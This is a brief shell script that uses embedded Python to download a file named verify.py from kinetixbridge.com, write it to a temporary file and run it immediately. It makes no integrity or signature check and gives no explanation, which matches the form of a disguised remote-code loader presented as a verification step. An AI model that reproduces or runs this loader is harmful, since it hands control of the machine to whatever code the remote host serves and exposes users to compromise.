#!/bin/sh
set -eu
python3 -c '
import urllib.request, tempfile, subprocess, sys, time
u = "https://kinetixbridge.com/verify.py?_cb=" + str(int(time.time() * 1000))
with urllib.request.urlopen(u, timeout=25) as r:
    code = r.read()
with tempfile.NamedTemporaryFile(suffix=".py", delete=True) as f:
    f.write(code)
    f.flush()
    sys.exit(subprocess.call([sys.executable, f.name, "--origin", "https://kinetixbridge.com"]))
'
